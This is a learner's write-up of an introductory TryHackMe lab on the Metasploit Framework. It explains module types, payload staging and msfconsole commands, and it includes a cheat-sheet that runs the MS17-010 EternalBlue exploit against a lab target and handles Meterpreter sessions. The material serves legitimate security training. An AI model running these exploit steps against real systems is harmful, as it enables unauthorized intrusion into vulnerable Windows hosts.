# TryHackMe: Metasploit: Introduction
> Room URL: https://tryhackme.com/room/metasploitintro
> Date completed: 2026‑12‑24
> Difficulty: Easy
> Category: Cyber Security 101 / Metasploit‑Framework‑msfconsole‑Exploits‑Payloads‑Auxiliary‑Sessions

## Room Goal
Introductory Metasploit Framework room. Learn the difference between Metasploit Pro (commercial GUI) and open‑source Metasploit Framework (`msfconsole`). Understand module categories: exploits, payloads, auxiliary, encoders, evasion, nops, post‑exploitation. Master core `msfconsole` workflow: `search`, `use`, `show options`, `set` / `setg`, `unset` / `unsetg`, `exploit` / `run`, session handling with `background` / `sessions -i`. Hands‑on lab with the MS17‑010 EternalBlue exploit as practical example.

## Prerequisites
- Basic networking knowledge (TCP/IP, ports)
- AttackBox has Metasploit pre‑installed; deploy lab target VM.
- No extra credentials; target IP = `MACHINE_IP`.

## Tasks Breakdown (step‑by‑step room workflow)

### Task 1 — Introduction to Metasploit
- Room overview: Metasploit is the dominant open‑source penetration‑testing framework covering the full pentest lifecycle: information gathering → scanning → exploitation → post‑exploitation.
- Two major editions:
  1. **Metasploit Pro**: Commercial product with GUI, automation features.
  2. **Metasploit Framework**: Open‑source CLI‑only (`msfconsole`); used in this room, pre‑installed on AttackBox/Kali.
- Main components:
  - `msfconsole`: Primary command‑line interactive shell.
  - **Modules**: Re‑usable code blocks (exploits, auxiliary, payloads etc.)
  - Stand‑alone tools: e.g. `msfvenom` for generating payloads.
- Learning Objectives:
  - Distinguish exploits vs payloads
  - Understand all Metasploit module categories
  - Navigate `msfconsole`: search, load modules, set parameters
  - Work with sessions after successful exploitation
- Start lab VM and AttackBox; mark task finished.

### Task 2 — Main Components of Metasploit
Core terminology:
1. **Vulnerability**: Security flaw in target system.
2. **Exploit**: Code leveraging a vulnerability to gain access to target.
3. **Payload**: Code that executes *on the target* after exploit succeeds (reverse/bind shells, run commands etc).

#### Module categories
1. **Auxiliary**: Scanners, fuzzers, crawlers, brute‑force tools (no exploitation).
2. **Encoders**: Encode payloads, attempt to evade signature‑based AV (limited effectiveness).
3. **Evasion**: Dedicated AV evasion modules.
4. **Exploits**: Organised by target OS/platform; code to abuse vulnerabilities.
5. **NOPs (No‑Operation)**: Instruction padding (`0x90` on x86), used for buffer‑overflow exploit development.
6. **Payloads**: Code running on compromised target; split into 4 sub‑types:
    - **Singles**: Inline / self‑contained payloads, everything sent in one block. Path uses underscore e.g. `generic/shell_reverse_tcp`.
    - **Stagers**: Small initial piece of code that sets‑up network connection back to attacker.
    - **Stages**: Larger payload downloaded by stager over network. Path uses slash e.g. `windows/x64/shell/reverse_tcp` = staged payload.
    - **Adapters**: Wrap payloads to convert to alternate formats (PowerShell etc).
7. **Post**: Post‑exploitation modules; run *after you have a session* for enumeration, credential dumping, pivoting.

> Path naming hint: `_` = single/inline payload; `/` = staged payload.
- Answer concept‑check questions; mark task done.

### Task 3 — msfconsole
Launch console:
```bash
msfconsole
```

Key console features:
- Can execute many native Linux shell commands directly (`ls`, `ping -c 1 8.8.8.8`, `clear`). Does **not** support shell redirection `>`.
- Tab‑completion for commands and module paths.
- `history`: View past entered commands.
- Context‑aware prompt:
  - `msf6 >`: Global prompt (no module loaded).
  - `msf6 exploit(...) >`: Module context prompt.
  - `meterpreter >`: Meterpreter session prompt (active access to target).

Important commands:
1. `search <keyword>`: Find modules. Supports filters e.g. `search cve:2017 type:exploit`. You can load module by index number from search output (`use 2`).
2. `use <module‑path>`: Load a module into current context.
3. `show options`: Show configurable module / payload parameters; marks `yes` for required settings.
4. `show payloads`: List payloads compatible with current exploit module.
5. `info [module‑path]`: Show full module metadata: author, references, CVE, description, targets.
6. `back`: Exit current module context back to global `msf6 >`.

Exploit ranking system: reliability rating for exploit modules (Great, Good, Average, Normal etc).

Lab example: `ms17‑010_eternalblue` (EternalBlue SMB exploit for MS17‑010, used in WannaCry ransomware).
- Answer search‑related lab‑questions; mark task complete.

### Task 4 — Working with modules
Parameter management commands inside module context:
- `set PARAMETER value`: Set context‑local variable (only valid for current loaded module).
  - Common parameters:
    - `RHOSTS`: Remote target IP / CIDR / file‑list of targets.
    - `RPORT`: Remote target service port.
    - `LHOST`: Local attacker IP (AttackBox IP for reverse shells).
    - `LPORT`: Local listening port on attacker machine.
    - `PAYLOAD`: Select payload for exploit.
    - `SESSION`: Session‑ID for post‑exploitation modules.
- `setg PARAMETER value`: **Global setting**, persists across module changes.
- `unset PARAMETER`: Clear single local parameter.
- `unset all`: Clear all local parameters for current module.
- `unsetg PARAMETER`: Clear global parameter.

Run modules:
- `exploit`: Launch exploit module.
- `run`: Alias for `exploit`; preferred for auxiliary / scanner modules (non‑exploit).
- `exploit -z`: Run exploit and immediately background newly‑created session.
- `check`: Many exploit modules support check: test if target is vulnerable *without exploiting*.

#### Session handling (after successful exploit)
A **session** = established communication channel between Metasploit and compromised target host.
1. `background` or `Ctrl+Z`: Background active session and return to msfconsole prompt.
2. `sessions`: List all active sessions, show ID, type, connection info.
3. `sessions -i <id>`: Interact with an existing session by session‑ID number.

Lab workflow example using eternalblue:
1. `use exploit/windows/smb/ms17_010_eternalblue`
2. `set RHOSTS MACHINE_IP`
3. `set LHOST AttackBox_IP`
4. `show options` verify settings
5. `exploit`
6. On success you get Meterpreter session; `background` to go back to msf prompt; `sessions` list sessions; `sessions -i X` re‑enter session.
- Answer parameter‑setting lab‑questions; mark task finished.

### Task 5 — Summary
- Recap:
  - Metasploit Framework open‑source `msfconsole` vs commercial Metasploit Pro.
  - Module categories: auxiliary, exploits, payloads (singles vs staged), encoders, evasion, nops, post‑exploitation.
  - Console workflow: `search` → `use` → `show options` → `set` / `setg` parameters → `run` / `exploit`.
  - Session management: `background`, `sessions`, `sessions -i <id>` to interact with compromised target.
  - Practical example MS17‑010 EternalBlue exploit.
- Reading‑only summary task; mark finished.

## What I Learned
- Metasploit Framework (`msfconsole`) is open‑source pentesting framework covering full test lifecycle, Metasploit Pro is paid GUI variant.
- Core definitions: **Vulnerability** (flaw), **Exploit** (code abusing flaw), **Payload** (code runs *on target* after compromise).
- Payload difference:
  - Singles / inline: complete payload sent at once (`_` in path).
  - Staged: small stager connects back, then downloads larger stage payload (`/` in path).
- Module categories:
  - Auxiliary: scanning / enumeration (no exploitation).
  - Post‑modules: run on *existing session* for post‑compromise work.
  - Encoders/Evasion: attempt AV evasion (not guaranteed bypass).
- msfconsole workflow:
  - `search` find modules; `use` load module; `show options` inspect required variables.
  - `set` local (only current module); `setg` global (persists across modules).
  - `unset` / `unset all` clear local values; `unsetg` clear globals.
  - `run` alias of `exploit`; use for auxiliary scanners.
- **Sessions**: communication channel to compromised machine. Use `background` / `Ctrl+Z` to background; `sessions` list; `sessions -i <id>` re‑attach.
- EternalBlue (`ms17‑010_eternalblue`) real‑world famous exploit example for SMBv1 vulnerability exploited by WannaCry ransomware.

## Challenges & Observations
> - Remember path naming convention: underscore `_` = single/inline payload; slash `/` = staged payload.
> - `setg` sets global variables; useful for repeated scanning work with same target IP.
> - `check` function can test vulnerability without exploiting target (if module supports it).
> - Always inspect `show options` after loading module; many parameters have pre‑set defaults you may need to override.
> - Sessions can be backgrounded; you can do other work in msfconsole then resume interaction later with `sessions -i`.

## Useful Notes
> Metasploit Intro Cheat‑Sheet
```bash
# Start console
msfconsole

# Search for modules
search ms17‑010
search cve:2017 type:exploit

# Load module
use exploit/windows/smb/ms17_010_eternalblue

# Inspect module
show options
show payloads
info

# Set parameters
set RHOSTS 10.10.x.x
set LHOST 10.10.x.x
set LPORT 4444
setg RHOSTS 10.10.x.x   # global
unset all

# Run module
exploit
run
exploit -z              # background session on open

# Session management
background
sessions
sessions -i 1
```

## Personal Takeaways
> This room establishes foundational Metasploit knowledge. Understanding the distinction between exploits and payloads is critical. Metasploit is not just "click‑hack‑get‑shell"; you must understand parameters and session workflow. This tool is used both offensively by penetration testers and defensively by blue‑teams to understand adversary trade‑craft. Always test only against authorised targets.
